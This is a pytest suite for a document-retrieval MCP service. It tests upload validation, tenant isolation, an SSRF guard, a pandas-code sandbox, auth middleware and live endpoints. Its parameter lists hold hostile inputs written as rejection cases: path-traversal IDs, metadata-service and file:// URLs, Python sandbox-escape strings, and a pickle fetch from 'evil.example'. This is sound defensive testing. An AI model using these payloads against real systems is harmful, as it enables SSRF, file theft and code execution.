"""DocRAG tests: storage, tenant isolation, SSRF guard, sandbox, and the live service."""

from __future__ import annotations

import json

import pytest

from tests.conftest import FACT_BUDGET, FACT_CODENAME

# ════════════════════════════════════════════════════════════════════
# Offline — document storage
# ════════════════════════════════════════════════════════════════════


@pytest.fixture()
def store(tmp_path, monkeypatch):
    from mcp_server.services import documents as docs
    from mcp_server.services import retrieval

    monkeypatch.setattr(docs, "STORAGE_PATH", str(tmp_path / "storage"))
    monkeypatch.setattr(docs, "TEMP_FILES_PATH", str(tmp_path))
    monkeypatch.setattr(retrieval, "FAISS_INDEX_PATH", str(tmp_path / "indexes"))
    (tmp_path / "storage").mkdir()
    return docs


class TestDocumentStorage:

    def test_upload_returns_stable_document_id(self, store, sample_pdf):
        meta, duplicate = store.store_document("acme", "report.pdf", sample_pdf)
        assert store.DOC_ID_RE.match(meta.document_id)
        assert duplicate is False
        assert meta.doc_type == "pdf" and meta.size_bytes == len(sample_pdf)

    def test_duplicate_upload_is_detected_and_not_stored_twice(self, store, sample_pdf):
        first, _ = store.store_document("acme", "report.pdf", sample_pdf)
        second, duplicate = store.store_document("acme", "renamed-copy.pdf", sample_pdf)
        assert duplicate is True
        assert second.document_id == first.document_id
        assert len(store.list_documents("acme")) == 1

    def test_same_content_gets_different_ids_per_tenant(self, store, sample_pdf):
        a, _ = store.store_document("acme", "r.pdf", sample_pdf)
        b, _ = store.store_document("globex", "r.pdf", sample_pdf)
        assert a.document_id != b.document_id

    def test_other_tenant_cannot_read_a_document(self, store, sample_pdf):
        from mcp_server.core.errors import DocumentNotFoundError

        meta, _ = store.store_document("acme", "r.pdf", sample_pdf)
        with pytest.raises(DocumentNotFoundError):
            store.read_document_bytes("globex", meta.document_id)
        with pytest.raises(DocumentNotFoundError):
            store.get_document("globex", meta.document_id)
        assert store.list_documents("globex") == []

    def test_delete_removes_document(self, store, sample_pdf):
        from mcp_server.core.errors import DocumentNotFoundError

        meta, _ = store.store_document("acme", "r.pdf", sample_pdf)
        store.delete_document("acme", meta.document_id)
        with pytest.raises(DocumentNotFoundError):
            store.get_document("acme", meta.document_id)

    def test_other_tenant_cannot_delete(self, store, sample_pdf):
        from mcp_server.core.errors import DocumentNotFoundError

        meta, _ = store.store_document("acme", "r.pdf", sample_pdf)
        with pytest.raises(DocumentNotFoundError):
            store.delete_document("globex", meta.document_id)
        assert store.get_document("acme", meta.document_id)

    @pytest.mark.parametrize("name", ["malware.exe", "archive.zip", "script.py", "noextension", "old.doc"])
    def test_unsupported_types_are_rejected(self, store, name):
        from mcp_server.core.errors import ValidationError

        with pytest.raises(ValidationError, match="Unsupported file type"):
            store.store_document("acme", name, b"some bytes")

    def test_empty_file_is_rejected(self, store):
        from mcp_server.core.errors import ValidationError

        with pytest.raises(ValidationError, match="empty"):
            store.store_document("acme", "empty.pdf", b"")

    def test_oversized_file_is_rejected(self, store, monkeypatch):
        from mcp_server.core.errors import ValidationError

        limit = store.security_config.max_upload_bytes
        with pytest.raises(ValidationError, match="upload limit"):
            store.store_document("acme", "big.txt", b"a" * (limit + 1))

    def test_content_must_match_extension(self, store):
        from mcp_server.core.errors import ValidationError

        with pytest.raises(ValidationError, match="not a valid PDF"):
            store.store_document("acme", "fake.pdf", b"MZ\x90\x00 this is not a pdf")
        with pytest.raises(ValidationError):
            store.store_document("acme", "fake.docx", b"plain text pretending")
        with pytest.raises(ValidationError):
            store.store_document("acme", "fake.png", b"GIF89a....")

    @pytest.mark.parametrize("tenant", ["../etc", "a/b", "", " ", "x" * 80, "..", "a\\b", "t;rm"])
    def test_malicious_tenant_ids_are_rejected(self, store, sample_pdf, tenant):
        from mcp_server.core.errors import ValidationError

        if tenant.strip() == "":
            pytest.skip("blank tenant falls back to the default tenant by design")
        with pytest.raises(ValidationError):
            store.store_document(tenant, "r.pdf", sample_pdf)

    @pytest.mark.parametrize("doc_id", ["../../secret", "doc_../../x", "doc_XYZ", "", "doc_" + "a" * 23, "C:\\x"])
    def test_malicious_document_ids_are_rejected(self, store, doc_id):
        from mcp_server.core.errors import ValidationError

        with pytest.raises(ValidationError):
            store.get_document("acme", doc_id)

    def test_path_components_are_stripped_from_filenames(self, store, sample_pdf):
        meta, _ = store.store_document("acme", "..\\..\\windows\\evil.pdf", sample_pdf)
        assert meta.filename == "evil.pdf"


# ════════════════════════════════════════════════════════════════════
# Offline — resolver (document IDs, URL fetch disabled by default)
# ════════════════════════════════════════════════════════════════════

class TestResolver:

    async def test_url_fetch_is_disabled_by_default(self, store):
        from mcp_server.core.errors import ForbiddenError
        from mcp_server.services.resolver import resolve

        with pytest.raises(ForbiddenError, match="disabled"):
            await resolve("https://example.com/report.pdf", "acme")

    @pytest.mark.parametrize("ref", ["", "   ", "report.pdf", "/etc/passwd", "file:///etc/passwd", "C:\\secrets.txt"])
    async def test_non_id_references_are_rejected(self, store, ref):
        from mcp_server.core.errors import ValidationError
        from mcp_server.services.resolver import resolve

        with pytest.raises(ValidationError):
            await resolve(ref, "acme")

    async def test_unknown_document_id_is_not_found(self, store):
        from mcp_server.core.errors import DocumentNotFoundError
        from mcp_server.services.resolver import resolve

        with pytest.raises(DocumentNotFoundError):
            await resolve("doc_" + "0" * 24, "acme")

    async def test_resolve_is_tenant_scoped(self, store, sample_pdf):
        from mcp_server.core.errors import DocumentNotFoundError
        from mcp_server.services.resolver import resolve

        meta, _ = store.store_document("acme", "r.pdf", sample_pdf)
        ref, data = await resolve(meta.document_id, "acme")
        assert data == sample_pdf and ref.doc_type == "pdf"
        with pytest.raises(DocumentNotFoundError):
            await resolve(meta.document_id, "globex")


# ════════════════════════════════════════════════════════════════════
# Offline — SSRF guard
# ════════════════════════════════════════════════════════════════════

class TestSSRFGuard:

    @pytest.mark.parametrize("ip", [
        "127.0.0.1", "127.8.8.8", "10.0.0.5", "172.16.3.4", "192.168.1.1",
        "169.254.169.254", "0.0.0.0", "100.64.0.1", "224.0.0.1", "255.255.255.255",
        "::1", "fe80::1", "fc00::1", "fd12:3456::1", "::ffff:127.0.0.1",
        "::ffff:169.254.169.254", "::ffff:10.0.0.1", "64:ff9b::a00:1", "not-an-ip",
    ])
    def test_non_public_addresses_are_blocked(self, ip):
        from mcp_server.services.netguard import is_public_ip

        assert is_public_ip(ip) is False

    @pytest.mark.parametrize("ip", ["8.8.8.8", "1.1.1.1", "93.184.216.34", "2606:4700:4700::1111"])
    def test_public_addresses_are_allowed(self, ip):
        from mcp_server.services.netguard import is_public_ip

        assert is_public_ip(ip) is True

    @pytest.mark.parametrize("url", [
        "http://localhost/x.pdf", "http://127.0.0.1:8000/x.pdf", "http://[::1]/x.pdf",
        "http://169.254.169.254/latest/meta-data/", "http://metadata.google.internal/x",
        "http://10.1.2.3/x.pdf", "http://192.168.0.10/x.pdf", "http://0.0.0.0/x",
        "http://2130706433/x",               # decimal 127.0.0.1 -> resolved, see below
        "ftp://example.com/x.pdf", "file:///etc/passwd", "gopher://example.com/",
        "http://user:pass@example.com/x.pdf", "http://service.internal/x", "http:///nohost",
        "http://printer.local/x",
    ])
    async def test_dangerous_urls_are_rejected(self, url):
        from mcp_server.core.errors import MCPServerError
        from mcp_server.services.netguard import validate_public_url

        with pytest.raises(MCPServerError):
            await validate_public_url(url)

    async def test_hostname_resolving_to_private_ip_is_rejected(self, monkeypatch):
        """DNS-based bypass: a public-looking name that resolves to loopback."""
        import asyncio
        import socket

        from mcp_server.core.errors import ValidationError
        from mcp_server.services.netguard import validate_public_url

        async def fake_getaddrinfo(host, port, **kw):
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("127.0.0.1", port))]

        monkeypatch.setattr(asyncio.get_running_loop(), "getaddrinfo", fake_getaddrinfo)
        with pytest.raises(ValidationError, match="non-public"):
            await validate_public_url("https://innocent.example.com/report.pdf")

    async def test_mixed_public_and_private_resolution_is_rejected(self, monkeypatch):
        import asyncio
        import socket

        from mcp_server.core.errors import ValidationError
        from mcp_server.services.netguard import validate_public_url

        async def fake_getaddrinfo(host, port, **kw):
            return [
                (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", port)),
                (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("10.0.0.7", port)),
            ]

        monkeypatch.setattr(asyncio.get_running_loop(), "getaddrinfo", fake_getaddrinfo)
        with pytest.raises(ValidationError):
            await validate_public_url("https://rebind.example.com/x.pdf")

    async def test_redirect_to_internal_address_is_blocked(self, monkeypatch):
        """A public URL that 302s to the metadata service must not be followed."""
        import asyncio
        import socket

        import httpx

        from mcp_server.core.errors import MCPServerError
        from mcp_server.services import downloader
        from mcp_server.services.cache import download_cache

        async def fake_getaddrinfo(host, port, **kw):
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", port))]

        monkeypatch.setattr(asyncio.get_running_loop(), "getaddrinfo", fake_getaddrinfo)

        requested: list[str] = []

        def handler(request: httpx.Request) -> httpx.Response:
            requested.append(str(request.url))
            return httpx.Response(302, headers={"location": "http://169.254.169.254/latest/meta-data/"})

        client = httpx.AsyncClient(transport=httpx.MockTransport(handler), follow_redirects=False)
        monkeypatch.setattr(downloader, "_client", client)
        download_cache.clear()
        with pytest.raises(MCPServerError):
            await downloader.download("https://public.example.com/doc.pdf")
        assert requested == ["https://public.example.com/doc.pdf"], "the redirect target was fetched"
        await client.aclose()

    async def test_oversized_download_is_aborted(self, monkeypatch):
        import asyncio
        import socket

        import httpx

        from mcp_server.core.errors import ValidationError
        from mcp_server.services import downloader
        from mcp_server.services.cache import download_cache

        async def fake_getaddrinfo(host, port, **kw):
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", port))]

        monkeypatch.setattr(asyncio.get_running_loop(), "getaddrinfo", fake_getaddrinfo)
        limit = downloader.security_config.max_fetch_bytes

        def handler(request: httpx.Request) -> httpx.Response:
            return httpx.Response(200, content=b"x" * (limit + 10))

        client = httpx.AsyncClient(transport=httpx.MockTransport(handler), follow_redirects=False)
        monkeypatch.setattr(downloader, "_client", client)
        download_cache.clear()
        with pytest.raises(ValidationError, match="download limit"):
            await downloader.download("https://public.example.com/huge.pdf")
        await client.aclose()

    def test_downloader_never_auto_follows_redirects(self):
        from mcp_server.services.downloader import _get_client

        assert _get_client().follow_redirects is False


# ════════════════════════════════════════════════════════════════════
# Offline — spreadsheet code sandbox
# ════════════════════════════════════════════════════════════════════

class TestPandasSandbox:

    @pytest.mark.parametrize("code", [
        "pd.read_csv('C:/Windows/win.ini')",
        "pd.read_pickle('http://evil.example/x.pkl')",
        "df.to_csv('C:/out.csv')",
        "df.to_pickle('x.pkl')",
        "np.load('x.npy', allow_pickle=True)",
        "pd.io.common.get_handle('x', 'r')",
        "__import__('os').system('whoami')",
        "import os\nresult = os.getcwd()",
        "df.__class__.__mro__",
        "().__class__.__bases__[0].__subclasses__()",
        "open('secret.txt').read()",
        "eval('1+1')",
        "pd.eval('1+1')",
        "df._mgr",
        "getattr(pd, 'read_csv')('x')",
        "np.fromfile('x')",
        "def f():\n    return 1\nresult = f()",
        "x" * 2001,
        "",
    ])
    def test_unsafe_code_is_rejected(self, code):
        from mcp_server.tools.query import _validate_pandas_code

        assert _validate_pandas_code(code) is not None

    @pytest.mark.parametrize("code", [
        "df['Revenue'].sum()",
        "df[df['Region'] == 'East']['Revenue'].mean()",
        "df.groupby('Region')['Revenue'].sum().to_dict()",
        "filtered = df[df['Revenue'] > 100]\nresult = len(filtered)",
        "df.sort_values('Revenue', ascending=False).head(2).to_string()",
        "pd.to_numeric(df['Revenue']).max()",
    ])
    def test_ordinary_analysis_is_allowed(self, code, sample_csv):
        from mcp_server.tools.query import (
            _exec_pandas_code, _load_dataframes, _validate_pandas_code,
        )

        assert _validate_pandas_code(code) is None
        df, sheets, _ = _load_dataframes(sample_csv, "csv")
        assert _exec_pandas_code(df, sheets, code)

    def test_sandbox_computes_correct_answer(self, sample_csv):
        from mcp_server.tools.query import _exec_pandas_code, _load_dataframes

        df, sheets, _ = _load_dataframes(sample_csv, "csv")
        assert _exec_pandas_code(df, sheets, "df[df['Region']=='East']['Revenue'].sum()") == "320"


# ════════════════════════════════════════════════════════════════════
# Offline — middleware: auth helper, rate limiting, log redaction
# ════════════════════════════════════════════════════════════════════

class TestMiddleware:

    def _scope(self, auth: str | None):
        headers = [(b"authorization", auth.encode())] if auth is not None else []
        return {"type": "http", "headers": headers}

    def test_bearer_token_check(self, monkeypatch):
        from mcp_server.middleware import http

        monkeypatch.setattr(http, "security_config", type("C", (), {"auth_token": "s3cret-token"})())
        assert http.is_authorized(self._scope("Bearer s3cret-token")) is True
        assert http.is_authorized(self._scope("bearer s3cret-token")) is True
        assert http.is_authorized(self._scope("Bearer wrong")) is False
        assert http.is_authorized(self._scope("Basic s3cret-token")) is False
        assert http.is_authorized(self._scope("s3cret-token")) is False
        assert http.is_authorized(self._scope(None)) is False

    def test_no_token_configured_means_open(self, monkeypatch):
        from mcp_server.middleware import http

        monkeypatch.setattr(http, "security_config", type("C", (), {"auth_token": ""})())
        assert http.is_authorized(self._scope(None)) is True

    def test_rate_limit_buckets_are_per_tenant(self):
        from mcp_server.core.errors import RateLimitError
        from mcp_server.middleware.guards import _get_user_bucket, check_rate_limit

        _get_user_bucket("tenant-limited").tokens = 0.0
        with pytest.raises(RateLimitError):
            check_rate_limit("tool", client_id="tenant-limited")
        check_rate_limit("tool", client_id="tenant-other")  # unaffected

    def test_guarded_does_not_log_content_arguments(self):
        from mcp_server.middleware import _summarise_args

        async def tool(document_id: str, query: str, pandas_code: str = "", tenant_id: str = "default"):
            ...

        summary = _summarise_args(
            tool, (), {"document_id": "doc_abc", "query": "what is the secret salary of Bob?",
                       "pandas_code": "df['Salary']", "tenant_id": "acme"},
        )
        assert "salary" not in json.dumps(summary).lower()
        assert summary["query"] == "<33 chars>"
        assert summary["document_id"] == "'doc_abc'"

    async def test_tool_errors_do_not_leak_internals(self):
        from mcp_server.middleware import guarded

        @guarded(timeout=5)
        async def boom(tenant_id: str = "default"):
            raise RuntimeError("C:\\secret\\path\\db.sqlite password=hunter2")

        result = await boom(tenant_id="t-leak")
        assert result["code"] == "INTERNAL_ERROR"
        assert "hunter2" not in result["error"] and "secret" not in result["error"]


# ════════════════════════════════════════════════════════════════════
# Live — the running DocRAG service
# ════════════════════════════════════════════════════════════════════

TENANT = "pytest-docrag"


async def _call(open_session, name: str, **arguments) -> dict:
    async with open_session() as session:
        result = await session.call_tool(name, arguments)
    text = next((p.text for p in result.content if getattr(p, "text", None)), "{}")
    return json.loads(text)


@pytest.fixture()
def mcp_session(docrag_live, docrag_headers):
    """Factory for a real MCP client session.

    Returned as a context-manager factory (not a yielded session) because the
    MCP client's anyio cancel scopes must be entered and exited in the same
    task — which a pytest async-generator fixture does not guarantee.
    """
    from contextlib import asynccontextmanager

    from mcp.client.session import ClientSession
    from mcp.client.streamable_http import streamablehttp_client

    @asynccontextmanager
    async def open_session():
        async with streamablehttp_client(f"{docrag_live}/mcp", headers=docrag_headers) as (r, w, _):
            async with ClientSession(r, w) as session:
                await session.initialize()
                yield session

    return open_session


@pytest.fixture(scope="module")
def uploaded_pdf(docrag_live, docrag_headers, sample_pdf) -> str:
    import httpx

    resp = httpx.post(
        f"{docrag_live}/api/upload", params={"tenant_id": TENANT, "filename": "atlas.pdf"},
        content=sample_pdf, headers=docrag_headers, timeout=60, trust_env=False,
    )
    assert resp.status_code in (200, 201), resp.text
    return resp.json()["document_id"]


@pytest.mark.live
class TestLiveDocRAG:

    def test_health_endpoint(self, docrag_live):
        import httpx

        body = httpx.get(f"{docrag_live}/health", timeout=5, trust_env=False).json()
        assert body["status"] == "healthy" and body["models_loaded"] is True

    def test_mcp_endpoint_requires_token(self, docrag_live, docrag_headers):
        import httpx

        if not docrag_headers:
            pytest.skip("DocRAG is running without a token")
        payload = {"jsonrpc": "2.0", "id": 1, "method": "tools/list"}
        for headers in ({}, {"Authorization": "Bearer wrong-token"}):
            resp = httpx.post(f"{docrag_live}/mcp", json=payload, headers=headers, timeout=5, trust_env=False)
            assert resp.status_code == 401
        resp = httpx.post(f"{docrag_live}/api/upload?filename=a.txt", content=b"x", timeout=5, trust_env=False)
        assert resp.status_code == 401

    async def test_mcp_client_discovers_tools(self, mcp_session):
        async with mcp_session() as session:
            tools = {t.name: t for t in (await session.list_tools()).tools}
        for name in ("ingest_document", "list_documents", "retrieve_chunks", "process_document",
                     "chunk_document", "query_spreadsheet", "extract_pdf_text", "get_system_health"):
            assert name in tools
        schema = tools["retrieve_chunks"].inputSchema
        assert {"document_id", "query"} <= set(schema["properties"])
        assert "document_url" not in schema["properties"]

    def test_upload_rejections(self, docrag_live, docrag_headers):
        import httpx

        def up(name, content):
            return httpx.post(f"{docrag_live}/api/upload", params={"tenant_id": TENANT, "filename": name},
                              content=content, headers=docrag_headers, timeout=60, trust_env=False)

        assert up("virus.exe", b"MZ").status_code == 400
        assert up("empty.pdf", b"").status_code == 400
        assert up("fake.pdf", b"not a pdf at all").status_code == 400
        info = httpx.get(f"{docrag_live}/info", timeout=5, trust_env=False).json()
        too_big = b"a" * (info["limits"]["max_upload_mb"] * 1024 * 1024 + 1)
        assert up("big.txt", too_big).status_code == 413

    async def test_pdf_extraction(self, mcp_session, uploaded_pdf):
        out = await _call(mcp_session, "extract_pdf_text", document_id=uploaded_pdf, tenant_id=TENANT)
        assert FACT_CODENAME in out["text"] and out["char_count"] > 200

    async def test_chunking(self, mcp_session, uploaded_pdf):
        out = await _call(mcp_session, "chunk_document", document_id=uploaded_pdf, tenant_id=TENANT)
        assert out["chunk_count"] >= 1 and out["document_type"] == "pdf"
        assert all("importance_score" in c for c in out["chunks"])

    async def test_ingest_builds_index_then_is_idempotent(self, mcp_session, uploaded_pdf):
        first = await _call(mcp_session, "ingest_document", document_id=uploaded_pdf, tenant_id=TENANT)
        assert first["status"] == "ready" and first["chunk_count"] >= 1
        assert first["embedding_model"] in ("fast", "accurate")
        again = await _call(mcp_session, "ingest_document", document_id=uploaded_pdf, tenant_id=TENANT)
        assert again["already_indexed"] is True

    async def test_index_is_persisted_without_pickle(self, mcp_session, uploaded_pdf):
        from mcp_server.core.config import FAISS_INDEX_PATH
        import os

        await _call(mcp_session, "ingest_document", document_id=uploaded_pdf, tenant_id=TENANT)
        files = set(os.listdir(os.path.join(FAISS_INDEX_PATH, uploaded_pdf)))
        assert files == {"index.faiss", "chunks_meta.json", "index_meta.json"}

    async def test_retrieval_finds_the_right_passage(self, mcp_session, uploaded_pdf):
        out = await _call(mcp_session, "retrieve_chunks", document_id=uploaded_pdf,
                          query="What is the approved budget?", top_k=2, tenant_id=TENANT)
        assert out["total_chunks_indexed"] >= 1
        assert FACT_BUDGET in out["results"][0]["text"], "reranker should put the budget passage first"

    async def test_retrieval_with_no_matching_content_still_answers(self, mcp_session, uploaded_pdf):
        out = await _call(mcp_session, "retrieve_chunks", document_id=uploaded_pdf,
                          query="recipe for chocolate souffle", top_k=2, tenant_id=TENANT)
        assert "error" not in out and isinstance(out["results"], list)
        assert not any("souffle" in r["text"].lower() for r in out["results"])

    async def test_invalid_and_unknown_document_ids(self, mcp_session):
        bad = await _call(mcp_session, "retrieve_chunks", document_id="../../etc/passwd", query="x", tenant_id=TENANT)
        assert bad["code"] == "VALIDATION_ERROR"
        missing = await _call(mcp_session, "retrieve_chunks", document_id="doc_" + "0" * 24, query="x", tenant_id=TENANT)
        assert missing["code"] == "DOCUMENT_NOT_FOUND"

    async def test_url_references_are_refused(self, mcp_session):
        out = await _call(mcp_session, "process_document",
                          document_id="http://169.254.169.254/latest/meta-data/", tenant_id=TENANT)
        assert out["code"] in ("FORBIDDEN", "VALIDATION_ERROR")

    async def test_cross_tenant_retrieval_is_blocked(self, mcp_session, uploaded_pdf):
        out = await _call(mcp_session, "retrieve_chunks", document_id=uploaded_pdf,
                          query="budget", tenant_id="some-other-tenant")
        assert out["code"] == "DOCUMENT_NOT_FOUND"
        listed = await _call(mcp_session, "list_documents", tenant_id="some-other-tenant")
        assert uploaded_pdf not in [d["document_id"] for d in listed["documents"]]

    async def test_spreadsheet_query(self, mcp_session, docrag_live, docrag_headers, sample_csv):
        import httpx

        resp = httpx.post(f"{docrag_live}/api/upload", params={"tenant_id": TENANT, "filename": "sales.csv"},
                          content=sample_csv, headers=docrag_headers, timeout=60, trust_env=False)
        doc_id = resp.json()["document_id"]
        ok = await _call(mcp_session, "query_spreadsheet", document_id=doc_id,
                         pandas_code="df[df['Region']=='East']['Revenue'].sum()", tenant_id=TENANT)
        assert ok["result"] == "320"
        blocked = await _call(mcp_session, "query_spreadsheet", document_id=doc_id,
                              pandas_code="pd.read_csv('C:/Windows/win.ini')", tenant_id=TENANT)
        assert "not allowed" in blocked["error"]


# ---------------------------------------------------------------------------
# Batch D: cross-document hybrid search with page citations (live)
# ---------------------------------------------------------------------------

@pytest.mark.live
async def test_search_documents_finds_the_right_document_and_page(docrag_live, docrag_headers, mcp_session):
    import httpx
    from tests.conftest import make_pdf

    import uuid
    tenant = f"search-eval-{uuid.uuid4().hex[:8]}"   # fresh tenant: no leftovers from earlier runs
    files = {
        "fleet.pdf": make_pdf(["Fleet overview. Vehicles are serviced quarterly.",
                               "Maintenance log. Part number QX-7781 failed its brake inspection in May."]),
        "budget.pdf": make_pdf(["Budget summary. The marketing budget for 2026 is 2.4 million dollars.",
                                "Appendix. Office supplies are ordered monthly."]),
    }
    ids = {}
    for name, data in files.items():
        resp = httpx.post(f"{docrag_live}/api/upload", params={"tenant_id": tenant, "filename": name},
                          content=data, headers=docrag_headers, timeout=60, trust_env=False)
        assert resp.status_code in (200, 201), resp.text
        ids[name] = resp.json()["document_id"]

    out = await _call(mcp_session, "search_documents", query="Which part failed the brake inspection?",
                      top_k=3, tenant_id=tenant)
    assert out["documents_searched"] >= 2, out
    top = out["results"][0]
    assert top["document_id"] == ids["fleet.pdf"]
    assert "QX-7781" in top["text"]
    # The answer is on page 2; short pages may share one chunk (pp. 1-2).
    assert top["page"] <= 2 <= top["page_end"]
    assert top["citation"] in ("fleet.pdf, p. 2", "fleet.pdf, pp. 1-2")

    # Exact-token (BM25) query: a rare code, phrased without context.
    out = await _call(mcp_session, "search_documents", query="QX-7781", top_k=1, tenant_id=tenant)
    assert out["results"][0]["document_id"] == ids["fleet.pdf"]

    # Tenant isolation: another tenant sees none of these documents.
    other = await _call(mcp_session, "search_documents", query="brake inspection", tenant_id="someone-else")
    assert all(r["document_id"] not in ids.values() for r in other["results"])
